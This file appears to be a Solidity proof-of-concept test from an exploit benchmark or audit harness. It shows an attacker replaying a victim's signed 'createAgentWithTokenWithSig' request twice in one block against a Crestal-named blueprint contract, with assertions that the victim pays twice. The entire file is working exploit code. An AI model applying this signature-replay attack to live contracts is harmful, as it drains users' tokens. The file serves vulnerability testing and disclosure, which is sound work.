// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address signer = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        bytes32 pid = bytes32(0);
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        uint256 cost = 100e18;

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(signer, 2 * cost);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        (bytes memory sig, ) = generateSignature(pid, proposal, serverURL);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, workerAddress, serverURL, address(mockToken), sig
        );

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid, proposal, workerAddress, serverURL, address(mockToken), sig
        );
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(data);
        assertTrue(ok, "second same-block signed request should succeed and collide");

        assertEq(mockToken.balanceOf(signer), 0, "victim should have paid twice");
    }
}
